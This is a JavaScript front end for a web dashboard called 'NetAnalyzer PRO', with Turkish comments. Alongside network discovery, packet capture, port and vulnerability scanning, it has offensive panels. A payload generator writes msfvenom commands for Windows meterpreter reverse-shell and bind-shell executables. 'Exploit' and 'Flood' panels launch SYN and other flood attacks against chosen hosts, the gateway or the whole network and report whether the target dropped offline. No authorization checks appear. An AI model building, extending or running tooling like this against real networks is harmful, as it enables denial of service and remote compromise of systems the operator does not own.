// ══════════════════════════════════════════════════════════════════════════════
// NetAnalyzer PRO — app.js  (index.erb ID'lerine göre yeniden yazıldı)
// ══════════════════════════════════════════════════════════════════════════════
'use strict';

// ── STATE ────────────────────────────────────────────────────────────────────
let ws            = null;
let network       = null;
let devices       = [];
let packets       = [];
let protoStats    = {};
let pingHistory   = [];
let trafficData   = { labels: [], vals: [] };
let charts        = {};
let activeTasks   = {};
let currentNmapProfile = 'quick';
let floodJobId    = null;
let continuousPingTimer = null;

// ── UTILS ────────────────────────────────────────────────────────────────────
const $ = id => document.getElementById(id);
const setText  = (id, v) => { const e=$(id); if(e) e.textContent = v??'--'; };
const setVal   = (id, v) => { const e=$(id); if(e) e.value = v??''; };
const setHTML  = (id, v) => { const e=$(id); if(e) e.innerHTML = v; };
const setStyle = (id, p, v) => { const e=$(id); if(e) e.style[p]=v; };
const setProgress = (id, pct) => { const e=$(id); if(e) e.style.width=Math.min(100,Math.max(0,pct))+'%'; };

function fmt(bytes) {
  if(bytes<1024) return bytes+' B';
  if(bytes<1048576) return (bytes/1024).toFixed(1)+' KB';
  return (bytes/1048576).toFixed(1)+' MB';
}
function fmtUptime(sec) {
  const h=Math.floor(sec/3600), m=Math.floor((sec%3600)/60), s=sec%60;
  return `${h}h ${m}m ${s}s`;
}
function esc(s) {
  return String(s).replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;');
}
function now() {
  return new Date().toLocaleTimeString('tr-TR',{hour12:false});
}

async function api(path, opts={}) {
  try {
    const r = await fetch(path, {
      method: opts.method||'GET',
      headers: opts.body ? {'Content-Type':'application/json'} : {},
      body: opts.body ? JSON.stringify(opts.body) : undefined
    });
    return await r.json();
  } catch(e) {
    clog('system', `API error: ${path} — ${e.message}`, 'err');
    return null;
  }
}

function btn(id, loading=false) {
  const el=$(id); if(!el) return;
  el.disabled = loading;
  if(loading && !el._orig) el._orig = el.innerHTML;
  el.innerHTML = loading
    ? '<span class="sp"></span> Running...'
    : (el._orig||el.innerHTML);
  if(!loading) el._orig = null;
}

// ── CONSOLE LOG ──────────────────────────────────────────────────────────────
// index.erb'deki console id'leri:
// nmap-console, ping-console, port-console, http-console,
// trace-console, stress-console, dns-console, sec-console
function clog(tool, msg, type='info') {
  const row = document.createElement('div');
  row.className = 'con-line ' + type;
  row.innerHTML = `<span class="con-ts">${now()}</span><span style="color:var(--td);margin-right:6px">[${esc(tool)}]</span>${esc(String(msg))}`;

  // Her zaman event-box'a yaz
  const eb = $('event-box-content');
  if(eb) {
    const item = document.createElement('div');
    item.className = `event-item ${type==='err'?'error':type==='warn'?'warning':type==='ok'?'device':'info'}`;
    item.innerHTML = `<div class="event-time">${now()}</div><div class="event-msg">[${esc(tool)}] ${esc(String(msg))}</div>`;
    const placeholder = eb.querySelector('.dim');
    if(placeholder) placeholder.remove();
    eb.insertBefore(item, eb.firstChild);
    while(eb.children.length > 100) eb.removeChild(eb.lastChild);
    // Event box'ı göster
    const box = $('event-box');
    if(box) box.style.display = 'block';
  }

  // Tool-spesifik console
  const map = {
    'nmap':'nmap-console', 'port_scanner':'nmap-console',
    'ping':'ping-console', 'port':'port-console',
    'http':'http-console', 'http_tester':'http-console',
    'traceroute':'trace-console',
    'stress':'stress-console',
    'dns':'dns-console',
    'security':'sec-console', 'security_scorer':'sec-console',
    'threat_intel':'sec-console', 'firewall':'sec-console'
  };
  const cid = map[tool];
  if(cid) {
    const c = $(cid);
    if(c) {
      const empty = c.querySelector('.con-empty');
      if(empty) empty.remove();
      c.appendChild(row.cloneNode(true));
      c.scrollTop = c.scrollHeight;
      while(c.children.length > 300) c.removeChild(c.firstChild);
    }
  }
}

window.consoleClear = function(id) {
  const c=$(id);
  if(c) c.innerHTML = '<div class="con-empty" style="text-align:center;padding:20px;color:var(--td)">Cleared</div>';
};

// ── EVENT BOX (Draggable + Collapsible + Closable) ───────────
window.toggleEventBoxVisibility = function() {
  const box = $('event-box');
  if (!box) return;
  if (box.style.display === 'none') {
    box.style.display = '';
    box.classList.remove('closed');
    localStorage.setItem('eventbox_closed', 'false');
  } else {
    box.style.display = 'none';
    box.classList.add('closed');
    localStorage.setItem('eventbox_closed', 'true');
  }
};

window.toggleEventBox = function() {
  const box = $('event-box');
  if (!box) return;
  box.classList.toggle('collapsed');
  const icon = $('event-box-toggle-icon');
  if (icon) icon.textContent = box.classList.contains('collapsed') ? '▶' : '─';
};

function initEventBox() {
  const box = $('event-box');
  const header = $('event-box-header');
  const closeBtn = $('event-box-close-btn');
  const toggleBtn = $('event-box-toggle-icon');
  if (!box || !header) return;

  // Close button
  if (closeBtn) {
    closeBtn.addEventListener('click', function(e) {
      e.stopPropagation();
      box.style.display = 'none';
      box.classList.add('closed');
      localStorage.setItem('eventbox_closed', 'true');
    });
  }

  // Toggle collapse
  if (toggleBtn) {
    toggleBtn.addEventListener('click', function(e) {
      e.stopPropagation();
      window.toggleEventBox();
    });
  }

  // Restore state from localStorage
  if (localStorage.getItem('eventbox_closed') === 'true') {
    box.style.display = 'none';
  } else {
    box.style.display = '';
  }

  // ── Drag (pointer events) ──
  let dragActive = false;
  let dragStartX, dragStartY, dragOrigX, dragOrigY;

  function onDragStart(e) {
    if (closeBtn && closeBtn.contains(e.target)) return;
    if (toggleBtn && toggleBtn.contains(e.target)) return;
    // Allow drag on entire header
    if (!header.contains(e.target)) return;
    dragActive = true;
    var rect = box.getBoundingClientRect();
    dragOrigX = rect.left;
    dragOrigY = rect.top;
    dragStartX = e.clientX;
    dragStartY = e.clientY;
    box.classList.add('dragging');
    if (e.preventDefault) e.preventDefault();
  }

  function onDragMove(e) {
    if (!dragActive) return;
    var dx = e.clientX - dragStartX;
    var dy = e.clientY - dragStartY;
    box.style.left = (dragOrigX + dx) + 'px';
    box.style.top = (dragOrigY + dy) + 'px';
    box.style.right = 'auto';
  }

  function onDragEnd() {
    if (!dragActive) return;
    dragActive = false;
    box.classList.remove('dragging');
    localStorage.setItem('eventbox_left', box.style.left);
    localStorage.setItem('eventbox_top', box.style.top);
  }

  // Mouse events on header (full width)
  header.addEventListener('mousedown', onDragStart);
  document.addEventListener('mousemove', onDragMove);
  document.addEventListener('mouseup', onDragEnd);

  // Touch events
  header.addEventListener('touchstart', function(e) {
    var t = e.touches[0];
    onDragStart({ target: e.target, clientX: t.clientX, clientY: t.clientY, preventDefault: function() { e.preventDefault(); } });
  }, { passive: true });
  document.addEventListener('touchmove', function(e) {
    var t = e.touches[0];
    onDragMove({ clientX: t.clientX, clientY: t.clientY });
  }, { passive: true });
  document.addEventListener('touchend', onDragEnd, { passive: true });

  // Restore saved position
  var savedLeft = localStorage.getItem('eventbox_left');
  var savedTop = localStorage.getItem('eventbox_top');
  if (savedLeft && savedTop) {
    box.style.left = savedLeft;
    box.style.top = savedTop;
    box.style.right = 'auto';
  }
}

// ── NAV SCROLL ─────────────────────────────────────────────────
function initNavScroll() {
  const nav = document.querySelector('nav');
  if (!nav) return;

  // Scroll with mouse wheel
  nav.addEventListener('wheel', function(e) {
    if (nav.scrollWidth > nav.clientWidth) {
      nav.scrollLeft += e.deltaY;
      e.preventDefault();
    }
  }, { passive: false });

  // Restore scroll position
  var savedScroll = localStorage.getItem('nav_scroll');
  if (savedScroll) nav.scrollLeft = parseInt(savedScroll);
  nav.addEventListener('scroll', function() {
    localStorage.setItem('nav_scroll', nav.scrollLeft);
  });
}

// ── TAB NAVIGATION ───────────────────────────────────────────────────────────
function initTabs() {
  document.querySelectorAll('.tab').forEach(tab => {
    tab.addEventListener('click', () => {
      document.querySelectorAll('.tab').forEach(t => t.classList.remove('on'));
      document.querySelectorAll('.page').forEach(p => p.classList.remove('on'));
      tab.classList.add('on');
      const page = $('p-' + tab.dataset.tab);
      if(page) page.classList.add('on');
    });
  });
}

// ── WEBSOCKET ────────────────────────────────────────────────────────────────
function connectWS() {
  const proto = location.protocol==='https:' ? 'wss:' : 'ws:';
  ws = new WebSocket(`${proto}//${location.host}/ws`);

  ws.onopen = () => clog('system','WebSocket bağlandı','ok');

  ws.onmessage = ev => {
    try { handleWS(JSON.parse(ev.data)); } catch(e) {}
  };

  ws.onclose = () => {
    clog('system','WS kesildi — yeniden bağlanıyor...','warn');
    setTimeout(connectWS, 3000);
  };
  ws.onerror = () => {};
}

function handleWS(msg) {
  const {event, data} = msg;
  switch(event) {
    case 'network_discovered':
    case 'network_ready':
      updateNetworkDisplay(data.network || data); break;
    case 'devices_updated':
    case 'devices_ready':
      updateDeviceList(data.devices || data); break;
    case 'alert':
      addAlert(data); break;
    case 'packet_captured':
      addPacket(data); break;
    case 'nmap_complete':
    case 'nmap_progress':
      handleNmapWS(event, data); break;
    case 'stress_progress':
      handleStressProgress(data); break;
    case 'stress_complete':
      handleStressComplete(data); break;
    case 'bandwidth_result':
      handleBandwidthResult(data); break;
    case 'flood_complete':
      handleFloodComplete(data); break;
    case 'exploit_complete':
      handleExploitComplete(data); break;
    case 'remote_scan_complete':
      handleRemoteComplete(data); break;
    case 'vuln_scan_complete':
      handleVulnComplete(data); break;
    case 'security_result':
      handleSecurityResult(data); break;
    case 'task_done':
    case 'task_stopped':
      delete activeTasks[data.task_id]; refreshTaskCount(); break;
    case 'log':
      clog(data.tool||'system', data.message, data.type||'info'); break;
    case 'stability_done':
      clog('stability',`Uptime: ${data.uptime_percent}% | Drops: ${data.drops}`,'info'); break;
    case 'scan_completed':
      if(data.network) updateNetworkDisplay(data.network);
      if(data.devices) updateDeviceList(data.devices.devices||[]); break;
  }
}

// ── METRICS POLL ─────────────────────────────────────────────────────────────
async function pollMetrics() {
  const data = await api('/api/metrics');
  if(!data) return;

  // Header stats (index.erb ID'leri)
  setText('h-pkts',   data.packets_total||0);
  setText('h-hosts',  data.devices||0);
  setText('h-alerts', data.alerts||0);

  // Threat score — monitor page
  const threat = data.threat_score||0;
  setText('sec-score', 100-threat);
  setProgress('sec-bar', 100-threat);
  const secBar = $('sec-bar');
  if(secBar) secBar.style.background = threat>60?'var(--r)':threat>30?'var(--w)':'var(--g)';

  // Device count — monitor page
  setText('device-count', data.devices||0);

  // Traffic chart güncelle
  trafficData.labels.push(now());
  trafficData.vals.push(data.packets_total||0);
  if(trafficData.labels.length > 30) {
    trafficData.labels.shift(); trafficData.vals.shift();
  }
  updateTrafficChart();
}

function refreshTaskCount() {
  // task count h-alerts veya custom gösterge yok — sadece log
}

// ── NETWORK DISPLAY ──────────────────────────────────────────────────────────
// index.erb'deki network ID'leri:
// header: header-network-ip, header-gateway, header-device-count, header-interface
// monitor: net-my-ip, net-gateway-display, net-iface-display, net-subnet-display
// nmap: nmap-network-ip, nmap-gateway, nmap-subnet, nmap-target-sel
// vuln: vuln-my-ip, vuln-network, vuln-sel
// ping: ping-my-network, ping-gateway, ping-sel, ping-target
// port: port-my-network, port-sel
// sec: sec-my-network, sec-sel
// payload: payload-my-ip, payload-lhost

function updateNetworkDisplay(net) {
  if(!net) return;
  network = net;
  const ip    = net.ip    || '--';
  const gw    = net.gateway || '--';
  const iface = net.interface || '--';
  const cidr  = net.cidr  || 24;
  const netAddr = net.network || '--';
  const subnet  = net.subnet  || '--';
  const bcast   = net.broadcast || '--';

  // Header bar
  setText('header-network-ip',   ip);
  setText('header-gateway',      gw);
  setText('header-interface',    iface);

  // Monitor page
  setText('net-my-ip',           ip);
  setText('net-gateway-display', gw);
  setText('net-iface-display',   iface);
  setText('net-subnet-display',  `${netAddr}/${cidr}`);
  const statusBox = $('net-status-box');
  if(statusBox) statusBox.textContent = `✓ Network detected: ${ip}/${cidr} via ${iface}`;

  // Network page
  setVal('net-iface',    iface);
  setVal('net-myip',     ip);
  setVal('net-subnet',   subnet);
  setVal('net-range',    `${netAddr}/${cidr}`);
  setVal('net-gateway',  gw);
  setVal('net-broadcast', bcast);

  // Tool pages - network display
  setText('nmap-network-ip',  ip);
  setText('nmap-gateway',     gw);
  setText('nmap-subnet',      `${netAddr}/${cidr}`);
  setText('vuln-my-ip',       ip);
  setText('vuln-network',     netAddr);
  setText('ping-my-network',  ip);
  setText('ping-gateway',     gw);
  setText('port-my-network',  netAddr);
  setText('sec-my-network',   netAddr);
  setText('payload-my-ip',    ip);
  setVal('payload-lhost',     ip);

  // Aux/Exploit/Flood/Remote network display
  ['aux-my-network','exp-my-network','flood-my-network','remote-my-network'].forEach(id => setText(id, netAddr));

  // Network gelince hemen selector'ları doldur
  fillSelectors();
  drawTopologyMap();
}

// ── DEVICE LIST ──────────────────────────────────────────────────────────────
function updateDeviceList(devs) {
  if(!devs) return;
  devices = Array.isArray(devs) ? devs : Object.values(devs);
  const count = devices.length;

  setText('device-count',        count);
  setText('header-device-count', count);
  setText('exp-device-count',    count);
  setText('flood-device-count',  count);

  // Monitor devices table (index.erb: devices-tbody)
  const tbody = $('devices-tbody');
  if(tbody) {
    if(!count) {
      tbody.innerHTML = '<tr><td colspan="6" class="dim" style="text-align:center;padding:32px">No devices found. Click Discover Network.</td></tr>';
    } else {
      tbody.innerHTML = devices.map(d => `
        <tr>
          <td><span class="status-dot ${d.status==='active'?'status-online':'status-offline'}"></span></td>
          <td style="font-family:var(--mono);color:var(--c)">${esc(d.ip||'')}</td>
          <td style="font-family:var(--mono);font-size:10px;color:var(--td)">${esc(d.mac||'Unknown')}</td>
          <td style="font-family:var(--mono);font-size:11px">${esc(d.hostname||'--')}</td>
          <td><span class="tag ${d.type==='arp_discovered'?'tgw':'tlan'}">${esc(d.type||'unknown')}</span></td>
          <td><button class="btn bc" style="padding:5px 10px;font-size:9px" onclick="window.quickScan('${esc(d.ip)}')">Scan</button></td>
        </tr>
      `).join('');
    }
  }

  // Tüm select box'ları doldur
  fillSelectors();
  updateDeviceUsage();
  drawTopologyMap();
}

function fillSelectors() {
  const gw   = network?.gateway;
  const myIp = network?.ip;
  const net  = network?.network;
  const cidr = network?.cidr;

  let opts = '<option value="">-- Select Target --</option>';

  // Her zaman kendi IP ve gateway'i ekle
  if(myIp) opts += `<option value="${esc(myIp)}">${esc(myIp)} (This Machine)</option>`;
  if(gw)   opts += `<option value="${esc(gw)}">${esc(gw)} (Gateway/Modem)</option>`;
  if(net)  opts += `<option value="${esc(net)}/${cidr||24}">${esc(net)}/${cidr||24} (Entire Network)</option>`;

  // Keşfedilen cihazları ekle
  if(devices.length > 0) {
    opts += '<option disabled>──── Discovered Devices ────</option>';
    opts += devices.map(d =>
      `<option value="${esc(d.ip)}">${esc(d.ip)}${d.hostname ? ' — ' + esc(d.hostname) : ''}${d.mac ? ' [' + esc(d.mac) + ']' : ''}</option>`
    ).join('');
  } else {
    opts += '<option disabled>──── No devices scanned yet ────</option>';
  }

  // index.erb'deki tüm selector ID'leri
  ['nmap-target-sel','vuln-sel','ping-sel','port-sel',
   'trace-sel','sec-sel','aux-sel','exp-sel',
   'flood-sel','device-detail-sel'].forEach(id => {
    const el = $(id);
    if(el) el.innerHTML = opts;
  });
}

window.quickScan = function(ip) {
  // Nmap tab'ına git ve IP'yi doldur
  const tab = document.querySelector('[data-tab="nmap"]');
  if(tab) tab.click();
  setVal('nmap-target', ip);
};

// ── ALERTS ───────────────────────────────────────────────────────────────────
function addAlert(alert) {
  const sev = alert.severity||'info';
  const div = document.createElement('div');
  div.className = `al al-${sev}`;
  div.innerHTML = `<div class="al-t">${esc(alert.title||'')}</div><div class="al-d">${esc(alert.detail||'')}${alert.recommendation?'<br><span style="color:var(--g)">→ '+esc(alert.recommendation)+'</span>':''}</div>`;
  const c = $('event-box-content');
  if(c) { c.insertBefore(div, c.firstChild); }
  const cnt = parseInt($('h-alerts')?.textContent||0)+1;
  setText('h-alerts', cnt);
}

// ── NETWORK DISCOVER ─────────────────────────────────────────────────────────
window.refreshNetwork = async function() {
  const spinner = $('net-spinner');
  if(spinner) spinner.style.display='inline-block';
  btn('net-status-box', true);
  clog('network','Ağ keşfi başlatılıyor...','info');

  const data = await api('/api/network/discover', {method:'POST', body:{}});
  if(data?.task_id) {
    clog('network','Keşif arka planda çalışıyor...','info');
    // 5 saniye sonra network ve devices'ı çek
    setTimeout(async () => {
      const net = await api('/api/network');
      if(net?.ip) updateNetworkDisplay(net);
      const devs = await api('/api/devices');
      if(Array.isArray(devs)) updateDeviceList(devs);
      if(spinner) spinner.style.display='none';
      clog('network','Keşif tamamlandı','ok');
    }, 5000);
  } else {
    if(spinner) spinner.style.display='none';
  }
};

// ── PACKET CAPTURE ───────────────────────────────────────────────────────────
window.startCapture = async function() {
  const iface = $('pkt-interface')?.value||'';
  const filter = $('pkt-filter')?.value||'';
  const data = await api('/api/capture/start',{method:'POST',body:{interface:iface,filter,count:500}});
  if(data) clog('capture','Capture başladı','ok');
};

window.stopCapture = async function() {
  await api('/api/capture/stop',{method:'POST'});
  clog('capture','Capture durduruldu','info');
};

window.clearPackets = function() {
  packets=[];
  setHTML('pkt-list','<div style="padding:40px;text-align:center;color:var(--td)">Cleared</div>');
  updateProtoChart();
};

function addPacket(pkt) {
  packets.unshift(pkt);
  if(packets.length>2000) packets.pop();

  const list=$('pkt-list');
  if(!list) return;
  if(list.children.length===1 && list.children[0].style?.textAlign==='center') list.innerHTML='';

  const proto=(pkt.proto||pkt.protocol||'OTHER').toUpperCase();
  const pbMap={TCP:'pkt-proto tcp',UDP:'pkt-proto udp',ICMP:'pkt-proto icmp',ARP:'pkt-proto tcp'};
  const pbCls=pbMap[proto]||'pkt-proto';
  const src=pkt.src||pkt.src_ip||'--';
  const dst=pkt.dst||pkt.dst_ip||'--';
  const ts=new Date((pkt.timestamp||pkt.time||Date.now()/1000)*1000).toLocaleTimeString('tr-TR',{hour12:false});

  const row=document.createElement('div');
  row.className='pkt-item';
  row.innerHTML=`<div class="pkt-time">${ts}</div><div class="pkt-src">${esc(src)}</div><div class="pkt-dst">${esc(dst)}</div><div><span class="${pbCls}">${proto}</span></div><div class="pkt-len">${pkt.length||'--'}</div><div style="color:var(--td);font-size:10px">${(pkt.src_port||'')}${pkt.dst_port?'→'+pkt.dst_port:''}</div><div class="pkt-info">${esc(pkt.info||pkt.raw||'')}</div>`;
  row.onclick=()=>{
    document.querySelectorAll('.pkt-item.selected').forEach(r=>r.classList.remove('selected'));
    row.classList.add('selected');
    const det=$('pkt-details');
    if(det) det.textContent=JSON.stringify(pkt,null,2);
  };

  list.insertBefore(row,list.firstChild);
  while(list.children.length>500) list.removeChild(list.lastChild);

  protoStats[proto]=(protoStats[proto]||0)+1;
  updateProtoChart();
}

// ── NMAP ─────────────────────────────────────────────────────────────────────
window.selectNmapProfile = function(profile) {
  currentNmapProfile = profile;
  document.querySelectorAll('.nmap-profile-btn').forEach(b=>{
    b.classList.toggle('active', b.dataset.profile===profile);
  });
  const customField=$('nmap-custom-ports-field');
  if(customField) customField.style.display = profile==='custom'?'block':'none';
  const portMap={quick:'1-100',standard:'1-1000',full:'1-65535'};
  if(profile!=='custom') setVal('nmap-ports', portMap[profile]||'1-1000');
};

window.startNmapScan = async function() {
  // Target: select box VEYA text input
  const sel   = $('nmap-target-sel')?.value;
  const input = $('nmap-target')?.value?.trim();
  const target = input||sel;
  if(!target) { alert('Please enter or select a target'); return; }

  const portMap={quick:'1-100',standard:'1-1000',full:'1-65535'};
  const ports = currentNmapProfile==='custom'
    ? ($('nmap-ports')?.value||'1-1000')
    : (portMap[currentNmapProfile]||'1-1000');

  btn('nmap-btn',true);
  setText('nmap-status','Scanning');
  setText('nmap-ports-found','0');
  setProgress('nmap-progress',0);
  setHTML('nmap-results','<div style="padding:32px;text-align:center;color:var(--td)"><span class="sp"></span> Scanning...</div>');
  setHTML('nmap-scan-info',`Scanning ${target} | ports: ${ports}`);

  clog('nmap',`Scan başladı: ${target} | ${ports}`,'info');

  const data = await api('/api/nmap/scan',{method:'POST',body:{
    target, ports,
    os_detect: $('nmap-os')?.checked||false,
    script_scan: $('nmap-scripts')?.checked||false,
    timeout:2, delay:0.01
  }});

  if(data?.scan_id) {
    activeTasks[data.scan_id]={tool:'nmap',target};
    pollNmap(data.scan_id);
  } else {
    btn('nmap-btn',false);
    setText('nmap-status','Error');
  }
};

window.scanCurrentNetwork = function() {
  if(!network) { alert('Önce "Discover Network" yapın'); return; }
  setVal('nmap-target', network.network+'/24');
  selectNmapProfile('standard');
  window.startNmapScan();
};

async function pollNmap(scanId) {
  const interval = setInterval(async()=>{
    const r = await api(`/api/nmap/status/${scanId}`);
    if(!r) return;
    if(r.status==='completed'||r.status==='error') {
      clearInterval(interval);
      btn('nmap-btn',false);
      setText('nmap-status', r.status==='completed'?'Done':'Error');
      setProgress('nmap-progress',100);
      if(r.open_ports) renderNmapResults(r);
      delete activeTasks[scanId];
    }
  }, 2000);
}

function handleNmapWS(event, data) {
  if(event==='nmap_progress') {
    setProgress('nmap-progress', data.progress||0);
    setText('nmap-status','Scanning');
    clog('nmap',`Port ${data.scanned||0}/${data.total||0} tarandı`,'info');
  }
  if(event==='nmap_complete') {
    btn('nmap-btn',false);
    setText('nmap-status','Done');
    setProgress('nmap-progress',100);
    renderNmapResults(data.results||data);
    clog('nmap','✅ Scan tamamlandı','ok');
  }
}

function renderNmapResults(data) {
  const ports = data.open_ports||[];
  setText('nmap-ports-found', ports.filter(p=>p.state==='open').length);

  const el=$('nmap-results');
  if(!el) return;
  if(!ports.length) {
    el.innerHTML='<div style="padding:32px;text-align:center;color:var(--td)">No open ports found</div>';
    return;
  }
  el.innerHTML = ports.map(p=>`
    <div class="scan-result-port ${p.state||'open'}">
      <div class="port-state ${p.state||'open'}">${p.state||'open'}</div>
      <div class="port-num">${p.port}</div>
      <div class="port-service">${esc(p.service||'--')}</div>
      <div class="port-banner">${esc(p.banner||'')}</div>
    </div>
  `).join('');

  if(data.os_guess) {
    const osEl=$('nmap-os-result');
    if(osEl) osEl.textContent=`${data.os_guess.name} (${data.os_guess.confidence})`;
  }
  if(data.scripts) {
    const scEl=$('nmap-scripts-result');
    if(scEl) scEl.textContent=JSON.stringify(data.scripts,null,2);
  }

  // Scan console'a da yaz
  ports.filter(p=>p.state==='open').forEach(p=>{
    clog('nmap',`${p.port}/tcp OPEN ${p.service||''} ${p.banner||''}`,'ok');
  });
}

// ── VULN SCAN ─────────────────────────────────────────────────────────────────
window.startVulnScan = async function() {
  const sel    = $('vuln-sel')?.value;
  const input  = $('vuln-target')?.value?.trim();
  const target = input||sel;
  if(!target) { alert('Please select or enter a target'); return; }

  btn('vuln-btn',true);
  setProgress('vuln-progress',10);
  setText('vuln-found','0');
  setHTML('vuln-results','<div style="padding:20px;color:var(--td)"><span class="sp"></span> Scanning...</div>');

  const data = await api('/api/vuln',{method:'POST',body:{target}});
  if(data?.task_id) {
    activeTasks[data.task_id]={tool:'vuln',target};
    clog('vulnerability_scanner',`Zafiyet taraması: ${target}`,'info');
    const iv=setInterval(async()=>{
      const tasks=await api('/api/tasks');
      if(!tasks?.active?.find(t=>t.id===data.task_id)){
        clearInterval(iv);
        btn('vuln-btn',false);
        setProgress('vuln-progress',100);
      }
    },2000);
  } else { btn('vuln-btn',false); }
};

function handleVulnComplete(data) {
  btn('vuln-btn',false);
  setProgress('vuln-progress',100);
  const vulns = data.vulnerabilities||[];
  setText('vuln-found', vulns.length);
  const maxSev = vulns.length ? (vulns.some(v=>v.severity==='high')?'HIGH':vulns.some(v=>v.severity==='medium')?'MED':'LOW') : 'NONE';
  setText('vuln-severity', maxSev);
  const el=$('vuln-results');
  if(!el) return;
  if(!vulns.length) { el.textContent='No vulnerabilities found.'; return; }
  el.innerHTML = vulns.map(v=>`
    <div class="al al-${v.severity||'info'}" style="margin-bottom:8px">
      <div class="al-t">Port ${v.port} — ${esc(v.service||'')} [${esc(v.severity||'')}]</div>
      <div class="al-d">${v.vulnerabilities?.map(x=>esc(x.name)).join(', ')||''}</div>
    </div>
  `).join('');
  clog('vulnerability_scanner',`${data.target}: ${vulns.length} zafiyet bulundu`,'warn');
}

// ── PAYLOAD ───────────────────────────────────────────────────────────────────
window.generatePayload = async function() {
  btn('payload-btn',true);
  const lhost = $('payload-lhost')?.value || network?.ip || '127.0.0.1';
  const lport = $('payload-lport')?.value || '4444';
  const payType = $('payload-type')?.value || 'reverse_tcp';

  const cmd = {
    reverse_tcp: `msfvenom -p windows/meterpreter/reverse_tcp LHOST=${lhost} LPORT=${lport} -f exe > shell.exe`,
    bind_tcp:    `msfvenom -p windows/meterpreter/bind_tcp LPORT=${lport} -f exe > bind.exe`,
    meterpreter: `msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=${lhost} LPORT=${lport} -f exe > meterpreter.exe`
  }[payType] || '';

  setVal('payload-output', cmd);
  setHTML('payload-info',`<span class="ok">✓ Payload oluşturuldu</span>\nType: ${payType}\nLHOST: ${lhost}\nLPORT: ${lport}`);
  const copyBtn=$('payload-copy');
  if(copyBtn) copyBtn.disabled=false;
  btn('payload-btn',false);
};

window.copyPayload = function() {
  const out=$('payload-output');
  if(out) navigator.clipboard.writeText(out.value).then(()=>clog('payload','Panoya kopyalandı','ok'));
};

// ── AUXILIARY ────────────────────────────────────────────────────────────────
window.runAuxiliary = async function() {
  const sel    = $('aux-sel')?.value;
  const input  = $('aux-target')?.value?.trim();
  const target = input||sel;
  if(!target) { alert('Please select or enter a target'); return; }
  const module = $('aux-module')?.value||'scanner_port';
  let opts={};
  try { opts=JSON.parse($('aux-opts')?.value||'{}'); } catch(e){}

  btn('aux-btn',true);
  setHTML('aux-status','<span class="sp"></span> Running module...');

  const data = await api('/api/msf',{method:'POST',body:{target,options:{scan_type:module,...opts}}});
  if(data?.task_id) {
    activeTasks[data.task_id]={tool:'aux',target};
    clog('aux',`Module ${module} başladı: ${target}`,'info');
    const iv=setInterval(async()=>{
      const tasks=await api('/api/tasks');
      if(!tasks?.active?.find(t=>t.id===data.task_id)){
        clearInterval(iv); btn('aux-btn',false);
        setText('aux-status','Completed');
        const res=await api(`/api/metasploit/auxiliary`);
        if(res) setHTML('aux-results',`<pre>${JSON.stringify(res,null,2)}</pre>`);
      }
    },2000);
  } else { btn('aux-btn',false); }
};

// ── EXPLOIT ───────────────────────────────────────────────────────────────────
window.sendExploit = async function() {
  const sel    = $('exp-sel')?.value;
  const input  = $('exp-target')?.value?.trim();
  const target = input||sel;
  if(!target) { alert('Please select or enter a target'); return; }

  const type      = $('exp-type')?.value||'syn_flood';
  const port      = parseInt($('exp-port')?.value||80);
  const intensity = {low:100,medium:1000,high:10000}[$('exp-intensity')?.value||'medium'];

  btn('exp-btn',true);
  setText('exp-target-status','ATTACKING');
  $('exp-target-status').style.color='var(--w)';
  setText('exp-packets-sent','0');
  setText('exp-duration','0s');
  setHTML('exp-status','<span class="sp"></span> Attack in progress...');

  const data = await api('/api/exploit/send',{method:'POST',body:{target,payload_type:type,options:{port,intensity}}});
  if(data) {
    clog('exploit',`Attack başladı: ${target} | ${type}`,'warn');
    let elapsed=0;
    const timer=setInterval(()=>{
      elapsed++;
      setText('exp-duration',elapsed+'s');
    },1000);
    // Poll status
    const iv=setInterval(async()=>{
      const st=await api(`/api/exploit/status/${encodeURIComponent(target)}`);
      if(st?.status==='completed'||st?.status==='error'){
        clearInterval(iv); clearInterval(timer);
        btn('exp-btn',false);
        handleExploitComplete(st);
      }
    },2000);
  } else { btn('exp-btn',false); }
};

function handleExploitComplete(data) {
  btn('exp-btn',false);
  const alive = data.target_alive!==false;
  setText('exp-target-status', alive?'ONLINE':'OFFLINE');
  $('exp-target-status').style.color = alive?'var(--g)':'var(--r)';
  setText('exp-packets-sent', data.connections_attempted||data.packets_sent||0);
  setHTML('exp-results',`<pre>${JSON.stringify(data,null,2)}</pre>`);
  setHTML('exp-status',`<span class="${alive?'ok':'err'}">${alive?'Target still online':'Target dropped!'}</span>`);
  clog('exploit',`${data.type}: target ${alive?'ONLINE':'OFFLINE'}`,'info');
}

// ── FLOOD ─────────────────────────────────────────────────────────────────────
window.startFlood = async function() {
  const sel    = $('flood-sel')?.value;
  const input  = $('flood-target')?.value?.trim();
  const target = input||sel;
  if(!target) { alert('Please select or enter a target'); return; }

  const type      = $('flood-type')?.value||'tcp_syn';
  const duration  = parseInt($('flood-duration')?.value||30);
  const intensity = parseInt($('flood-intensity')?.value||1000);
  const port      = parseInt($('flood-port')?.value||80);

  btn('flood-btn',true);
  $('flood-stop').disabled=false;
  setText('flood-sent','0'); setText('flood-rate','0');
  setText('flood-timer',`Running ${duration}s...`);
  setProgress('flood-progress',0);
  setHTML('flood-log','Starting flood...');

  const data=await api('/api/flood/start',{method:'POST',body:{target,type,duration,intensity,port}});
  if(data?.job_id) {
    floodJobId=data.job_id;
    clog('flood',`Flood başladı: ${target} | ${type} | ${duration}s`,'warn');
    let elapsed=0;
    const timer=setInterval(()=>{
      elapsed++;
      setProgress('flood-progress',(elapsed/duration)*100);
      setText('flood-timer',`${elapsed}s / ${duration}s`);
      if(elapsed>=duration) clearInterval(timer);
    },1000);
  } else { btn('flood-btn',false); $('flood-stop').disabled=true; }
};

window.stopFlood = async function() {
  if(floodJobId) await api(`/api/tasks/${floodJobId}`,{method:'DELETE'});
  btn('flood-btn',false);
  $('flood-stop').disabled=true;
  setText('flood-timer','Stopped');
  floodJobId=null;
};

function handleFloodComplete(data) {
  btn('flood-btn',false);
  $('flood-stop').disabled=true;
  setText('flood-sent',  data.packets_sent||0);
  setText('flood-rate',  data.req_per_sec||0);
  setText('flood-timer', 'Complete');
  setProgress('flood-progress',100);
  const alive=data.target_survived!==false;
  setText('flood-target-state', alive?'ONLINE':'OFFLINE');
  $('flood-target-state').style.color=alive?'var(--g)':'var(--r)';
  setHTML('flood-log',`<pre>${JSON.stringify(data,null,2)}</pre>`);
  clog('flood',`Flood tamamlandı: ${data.packets_sent} paket, hedef ${alive?'online':'offline'}`,'info');
}

